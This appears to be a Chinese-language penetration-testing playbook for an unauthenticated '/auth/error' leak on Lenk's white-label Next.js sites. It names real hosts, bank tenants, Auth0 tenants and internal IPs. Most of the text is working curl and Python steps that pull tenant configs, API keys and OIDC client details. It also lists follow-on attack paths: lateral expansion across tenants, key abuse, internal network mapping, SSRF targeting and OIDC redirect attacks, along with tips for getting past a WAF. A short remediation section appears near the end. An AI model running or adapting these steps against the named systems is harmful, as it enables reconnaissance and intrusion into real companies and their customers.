# Lenk 白标站点 /auth/error 匿名泄露内联运行时配置

## 1. 背景与原理

Lenk（getlenk.com）白标站点为 Next.js 构建，前端通过 `window['__ENV']` 内联注入全部
`NEXT_PUBLIC_*` 运行时变量。正常路径统一被 Auth0 网关挡在 `/auth/login`（307），但
`/auth/error` 这条错误页路由没有纳入鉴权 ACL，可以匿名渲染。

结果：一次 GET 就能拿到整平台的多租户配置。同一厂商下已确认三类实例：后台实例
（`admin.*`，页面 title 含 Backoffice）、前台业务实例（`app.*`）、以及 staging 白标集群
（`app|admin.<biz>.<client>.staging.<vendor-domain>`），三者均命中，泄露字段略有差异
（前台/生产实例还会从 `/auth/login` 的 307 Location 泄露 Auth0 参数；staging 实例
则在 `__ENV` 里直接给出全套 staging 租户与 Auth0 租户域名）。

## 2. 前置条件

- 目标 HTTPS 可达；**无需任何账号 / Cookie / token**
- curl 7.x 或任意浏览器；本机有代理时必须 `--noproxy '*'`
- 目标形态特征：响应头/HTML 含 `/_next/static/`，部署参数形如 `?dpl=<ver>`

## 3. 复现步骤

### 3.1 基线：确认登录墙覆盖范围

```bash
curl -sS --noproxy '*' -o /dev/null -D - \
  "https://<TARGET_HOST>/zzz-not-exist-$(date +%s)" | head -20
```

期望：

```
HTTP/2 307
location: https://<TARGET_HOST>/auth/login
```

顺带抓登录跳转本身（前台实例会在这里泄 Auth0 参数）：

```bash
curl -sS --noproxy '*' -o /dev/null -D - \
  "https://<TARGET_HOST>/auth/login" | grep -i '^location'
```

期望形如：

```
location: https://auth.<TENANT_DOMAIN>/authorize?response_type=code&client_id=<REDACTED>
  &redirect_uri=https%3A%2F%2F<TARGET_HOST>%2Fauth%2Fcallback
  &scope=openid%20profile%20email&code_challenge_method=S256
  &audience=https%3A%2F%2Fapi.internal.production.<VENDOR_DOMAIN>
```

### 3.2 打错误页

```bash
curl -sS --noproxy '*' -D auth_error.hdr -o auth_error.html \
  -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  "https://<TARGET_HOST>/auth/error"
```

实测回显（三实例，脱敏后）：

```
# 后台实例
HTTP/2 404
content-type: text/html; charset=utf-8
content-length: 41288
<title>undefined - Backoffice</title>

# 前台业务实例
HTTP/2 404
content-type: text/html; charset=utf-8
content-length: 26058

# staging 实例
HTTP/2 404
content-type: text/html; charset=utf-8
```

### 3.3 提取内联运行时配置

页面中存在形如下面的一段（同一行内，结尾带分号）：

```js
window['__ENV'] = {
  "NEXT_PUBLIC_TENANTS": "{\"<TENANT_A>\":{\"cwr\":{\"app_monitor_id\":\"<UUID>\"},\"domain\":\"admin.<biz>.<tenant>.<env>.<vendor-domain>\",\"places\":{\"api_key\":\"AIzaSy...<REDACTED>\"},\"recaptcha\":null},\"<TENANT_B>\":{...,\"places\":{\"api_key\":\"AIzaSy...<REDACTED>\"},...}, ...}",
  "NEXT_PUBLIC_AWS_REGION": "us-east-2",
  "NEXT_PUBLIC_SERVICE_VERSION": "v4.11.1",
  "NEXT_PUBLIC_METABASE_INSTANCE_URL": "https://data.reporting.<vendor-domain>",
  "NEXT_PUBLIC_POSTHOG_KEY": "phc_<REDACTED>",
  "NEXT_PUBLIC_MIXPANEL_TOKEN": "<REDACTED>",
  "NEXT_PUBLIC_TRACKJS_TOKEN": "<REDACTED>"
};
```

提取命令：

```bash
grep -oE "NEXT_PUBLIC_[A-Z_]+" auth_error.html | sort -u
# 取完整 JSON（该行很长，用 python 解更稳）
python3 - <<'PY'
import re, json
h = open('auth_error.html', encoding='utf-8', errors='replace').read()
m = re.search(r"window\['__ENV'\]\s*=\s*(\{.*?\});", h, re.S)
env = json.loads(m.group(1))
tenants = json.loads(env['NEXT_PUBLIC_TENANTS'])
for k, v in tenants.items():
    print(k, v.get('domain'), (v.get('places') or {}).get('api_key', '')[:12] + '...')
print({k: v for k, v in env.items() if k != 'NEXT_PUBLIC_TENANTS'})
PY
```

本例泄露面（prod 两实例均为 8 个白标租户；staging 实例为 12 个 staging 租户）：

- 每个租户的 `domain`：独立站点域名，`admin.*`（后台）与 `app.*`（前台业务）两套，
  且 **production 与 UAT 租户混在同一份配置里**（说明 UAT 与生产共用同一构建/配置）
- `places.api_key`：按租户签发，两把不同（前台实例实测）
- `cwr.app_monitor_id`：CWR 监控 ID
- 平台级：`NEXT_PUBLIC_SERVICE_VERSION`、`NEXT_PUBLIC_METABASE_INSTANCE_URL`、
  `NEXT_PUBLIC_POSTHOG_KEY`、`NEXT_PUBLIC_MIXPANEL_TOKEN`、
  `NEXT_PUBLIC_TRACKJS_TOKEN`、`NEXT_PUBLIC_AWS_REGION`、完整 `NEXT_PUBLIC_CONFIG`
- 前台实例额外：`/auth/login` 307 Location 里的 Auth0
  `client_id`、`redirect_uri`、`code_challenge_method=S256`、`audience`

> 真实 key/token/client_id 一律不入库，复现时从目标现取。

### 3.4 把 audience 当内部 API 测绘线索

```bash
AUD=$(curl -sS --noproxy '*' -o /dev/null -D - "https://<TARGET_HOST>/auth/login" \
  | grep -i '^location' | grep -oE 'audience=[^&]+' | cut -d= -f2- | python3 -c 'import sys,urllib.parse;print(urllib.parse.unquote(sys.stdin.read().strip()))')
echo "$AUD"
dig +short "$(echo "$AUD" | sed -E 's#^https?://##')"
```

实测 prod `audience` 指向 `https://api.internal.production.<vendor-domain>`，
其主机名公网 DNS 解析到 10.30.17.23 / 10.30.12.250 / 10.30.44.59（内网 10.30.0.0/16）。
staging 的 audience 则是 `https://api.internal.prescientsecurity.<vendor-domain>`。
**注意：解析到私网地址只说明后端 API 位于该网段，不代表可达**，连通性需单独实测；
该域名/网段作为后续内网测绘与 SSRF/代理路线的目标清单使用。

### 3.5 拿前端 chunk 清单（源码审计面）

```bash
grep -oE '/_next/static/chunks/[A-Za-z0-9._-]+\.js[^"]*' auth_error.html \
  | sort -u > chunks.txt
wc -l chunks.txt     # 后台实例 51 条

curl -sS --noproxy '*' -o chunk.js -w '%{http_code} %{size_download}\n' \
  "https://<TARGET_HOST>$(head -1 chunks.txt)"
```

实测：`200 / 40022B / content-type: application/javascript`，正文以
`"use strict";(self.webpackChunk_N_E=` 开头 —— chunk 匿名可读，可整包拉下来做
硬编码密钥 / 内部 API 路径 / 租户切换逻辑的审计。

## 4. 判据（三条同时成立）

1. 任意随机路径 307 → `/auth/login`（说明有统一登录墙）；
2. `/auth/error` 返回 `text/html` 且体积 ≫ 1 万字节（后台实例 41288B、前台实例 26058B），
   title 含产品名（后台实例 `undefined - Backoffice`）；
3. 正文含 `window['__ENV']` 与 `NEXT_PUBLIC_*`，其中 `NEXT_PUBLIC_TENANTS`
   是可解析的 JSON 字符串，含 `domain` / `places.api_key`。

加分判据：`/auth/login` 的 307 Location 带 `audience=`（指向内部 API 域名）与 `client_id=`。

## 5. 失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| 拿到 HTML 但只有几百字节、引用 main.js | 站点是 SPA 客户端路由，`/auth/error` 只是 fallback | 改去 bundle 里 grep `__ENV` / `NEXT_PUBLIC_` |
| 全部路径都 307，包括 /auth/error | 该实例的 ACL 覆盖完整 | 试 `/auth/error?error=xxx`、`/api/auth/error`、`/auth/callback`、`/auth/logout` 等相邻路由 |
| 返回代理页 / 000 | 本机代理污染 | `--noproxy '*'` 直连，核对 `HTTP/2` 与 `content-length` |
| 403 / 拦截页 | 边缘 WAF 对错误页也做了规则 | 换 UA（真实 Chrome）、降频、试同域其它租户域名 |
| 有 `__ENV` 但无 TENANTS | 服务端注入而非内联 | 看 `/_next/static/**/_buildManifest.js` 与 chunk 内 `process.env` 常量替换结果 |
| audience 解析到 10.x 但连不上 | 内网地址仅 DNS 记录外泄，无路由 | 只作测绘线索，别据此判定"内网入口已打通" |

## 6. 后续价值路径

1. `NEXT_PUBLIC_TENANTS` 的每个 `domain` → 对每个租户/前后台域名复跑本清单（横向扩面，
   实测同厂商 `admin.*` 与 `app.*` 两套都是同一漏洞）；
2. Google Places key → 校验 referrer/配额限制，判断能否被第三方滥用；
3. Metabase URL → 试探匿名 dashboard / 公开 question；
4. PostHog / Mixpanel / TrackJS token → 数据面与监控面入口线索；
5. chunk 清单 → 前端源码审计（硬编码凭据、内部 API 端点、租户切换逻辑），
   常能从中再挖出未授权 API；
6. Auth0 `client_id` + `audience` → 结合 `/.well-known/openid-configuration` 判断
   audience 是否允许其他 client 换 token（需谨慎、只在授权范围内）；内部 API 域名
   与解析到的私网段进目标清单。

## 7. 修复建议

- `/auth/error`（及其它 Next.js 错误页、`/404`、`/_next/*` 之外的静态路由）
  一并纳入 Auth0/边缘统一鉴权；
- 不要把 `NEXT_PUBLIC_TENANTS`（含各租户域名与 key）内联进错误页 HTML，
  改为运行时从受鉴权接口取；
- UAT/staging 租户配置不要与生产共用同一份构建产物；
- 去掉 `/auth/login` 跳转中不必要的 `audience` 暴露（或改用后端代换）。

## 8. 实例变体：staging 白标集群（`app|admin.<biz>.<client>.staging.<vendor-domain>`）

同一套问题在 staging 集群成立，且横向信息更集中：一次拿到该环境全部 12 个白标租户映射、
三套 Auth0 租户域名与 client_id、staging 专用内部 API audience。

### 8.1 目标形态

- 主机名形如 `app.hipotecarios.<client>.staging.<vendor-domain>`、
  `app.empresas.<client>.staging.<vendor-domain>`
- Next.js 中间件只放行 `/auth/*`，其余路径全部 307 到 `/auth/login?returnTo=...`

### 8.2 复现

```bash
H="<BIZ>.staging.<vendor-domain>"   # 例：app.hipotecarios.supv.staging.getlenk.com
# 基线
curl -sS --noproxy '*' -o /dev/null -D - "https://$H/zqx9nope-i7254" | head -3
# 期望：HTTP/2 307 + location: /auth/login?returnTo=%2Fzqx9nope-i7254

# 错误页
curl -sS --noproxy '*' -D stg.hdr -o stg.html \
  -H 'User-Agent: Mozilla/5.0 ... Chrome/131' "https://$H/auth/error"
# 期望：HTTP/2 404 + text/html; charset=utf-8 + 数万字节

python3 - <<'PY'
import re, json
h = open('stg.html', encoding='utf-8', errors='replace').read()
m = re.search(r"window\['__ENV'\]\s*=\s*(\{.*?\})", h, re.S)
env = json.loads(m.group(1))
print('ENV:', env.get('NEXT_PUBLIC_ENVIRONMENT'), env.get('NEXT_PUBLIC_SERVICE_VERSION'))
raw = env.get('NEXT_PUBLIC_TENANTS') or env.get('NEXT_PUBLIC_CONFIG')
cfg = json.loads(raw) if isinstance(raw, str) else raw
for k, v in cfg.items():
    print(k, '->', v.get('name'), v.get('region'), v.get('domain'))
PY
```

### 8.3 实测泄露面（脱敏）

- `NEXT_PUBLIC_ENVIRONMENT=prescientsecurity`、`NEXT_PUBLIC_SERVICE_VERSION=v4.11.1`
- `NEXT_PUBLIC_CONFIG` / `NEXT_PUBLIC_TENANTS` 内 12 个 staging 租户键名、显示名与 region
  （如 `supv_stg`=Supervielle Stg、`supv_sme_stg`=Supervielle SME Stg、
  `prescientsecurity1`=SBank、`hsp_stg`、`casanuestra_stg`、`maf_stg`=Carbank …）
- 三套 Auth0 租户域名：`lenk-supv-stg` / `lenk-supv-stg-b2b` / `lenk-supv-sme-stg`
  （随 `/auth/login` 或 `__ENV` 给出各环境 client_id）
- staging 内部 API audience：`https://api.internal.prescientsecurity.<vendor-domain>`
- Metabase / PostHog / Mixpanel / TrackJS token，服务版本 v4.11.1 / v8.29.3 / v8.29.5

### 8.4 价值与注意

- staging 租户名 + audience 域名直接给出该 staging 后端集群的内网域名锚点，
  可与 prod 实例（`api.internal.production.<vendor-domain>`）互为印证，用于横向扩面与内网测绘。
- staging 的 key/token/client_id 与 prod **不是同一批**，可调用性必须分别实测，不能直接套用 prod 结论。
- `NEXT_PUBLIC_CONFIG` 与 `NEXT_PUBLIC_TENANTS` 可能只出现其一，解析时两者都要尝试。

## 9. 实例变体：prod SME（empresas）两台前端 —— 双 IdP 栈（自建 IdP + Auth0）

prod SME 集群有两条独立登录链，**audience 相同但 IdP 不同**，必须分开看。这是本条最有
复用价值的形态：`/auth/login` 的 307 一跳就把「企业前端 ↔ 银行自建 IdP ↔ internal API」
三元组匿名拼出来。

### 9.1 复现（零 Cookie）

```bash
# 后台（Backoffice）
curl -sk --noproxy '*' -D - -o /dev/null \
  "https://admin.empresas.<client>.<bank>.getlenk.com/auth/login" \
  | grep -iE '^(HTTP|location|x-deployment-id|set-cookie)'

# 前台业务
curl -sk --noproxy '*' -D - -o /dev/null \
  "https://app.empresas.<client>.<bank>.getlenk.com/auth/login" \
  | grep -iE '^(HTTP|location|x-deployment-id|set-cookie)'
```

两台实测（2026-11-09，零 Cookie，HTTP/2）：

```
HTTP/2 307
x-deployment-id: v8.29.5
set-cookie: __txn_<state>=<A256GCM JWE>; Path=/; ...
location: https://<IDP>/authorize?scope=openid+profile+email+offline_access
        &audience=https%3A%2F%2Fapi.internal.production.<vendor>
        &client_id=<PUBLIC_CLIENT_ID>
        &redirect_uri=https%3A%2F%2F<HOST>%2Fauth%2Fcallback
        &response_type=code
        &code_challenge=<...>&code_challenge_method=S256&state=...&nonce=...
```

### 9.2 差异点（关键情报）

| 前端 | IdP | client 形态 |
|---|---|---|
| `admin.empresas.*`（后台） | **银行自建 IdP** `login.admin.financiacion.<bank-domain>`（不是 Auth0） | 公开客户端 + PKCE S256，无 secret 下发 |
| `app.empresas.*`（前台） | Auth0 SaaS 租户 `lenk-supv-sme-prd.us.auth0.com` | 公开客户端 + PKCE S256，无 secret 下发 |

- 两侧 `redirect_uri` 都是各自 host 的 `/auth/callback` —— 即**该 client 的合法回调白名单值**；
  两侧 `audience` 都是 `https://api.internal.production.<vendor-domain>`，说明企业平台后端
  只有一套 API 面（admin 与 app 共用）。
- 自建 IdP 是**独立 OIDC 攻击面**：已知 client_id + 合法 redirect_uri + PKCE S256 后，
  可据以测 redirect_uri 松弛/后缀匹配、client 混用、tenant/realm 注入、logout/post_logout
  回调等；Auth0 侧走通用 Auth0 检查。**两套策略不能互相套结论**，client_id 也不通用。
- `audience` 主机 `api.internal.production.<vendor-domain>` 的公网 A 记录为
  10.30.17.23 / 10.30.12.250 / 10.30.44.59（RFC1918，公网 curl 直接 000 超时）。
  这只是 DNS 拓扑泄露，**不是可达入口**，判定与默认池对照见 KB 523。
- 同域 staging 对应租户（`supv_sme_stg`）的 client_id 与 prod 不是同一批，需分别取。

### 9.3 判为 info-leak 而非未授权的理由

两个 client_id 都是 OAuth **公开客户端标识**（PKCE S256、无 secret 下发），OIDC 标准行为，
不是凭据。真正的泄露点是：① 名为 `internal.production` 的内部 API 主机名与内网 IP 进了
公共 DNS；② 自建 IdP 主机 + 企业前端 + internal API 的拓扑三元组可匿名拼出。
**证伪条件**：若自建 IdP 对该 client 关闭公开可用，或 DNS 收敛回公网地址，则降为低危。

### 9.4 复现失败时的常见原因

| 现象 | 原因 | 处理 |
|---|---|---|
| Location 里没有 audience/client_id | 该环境把授权参数改由后端代换 | 转 `/auth/error` 看 `__ENV`，或抓 chunk 内的 OIDC 配置 |
| 跳到 Auth0 而不是自建 IdP | 该租户只配了 Auth0 一种 connection | 以实际 Location 为准，别按租户名猜 IdP |
| 307 但 body 为空 | 正常（NextAuth 只给 Location + 事务 cookie） | 看响应头，不要等正文 |
| dig 回公网 IP | DNS 已收敛（或该环境未泄露） | 只记录，不要再用旧的 10.x 结论 |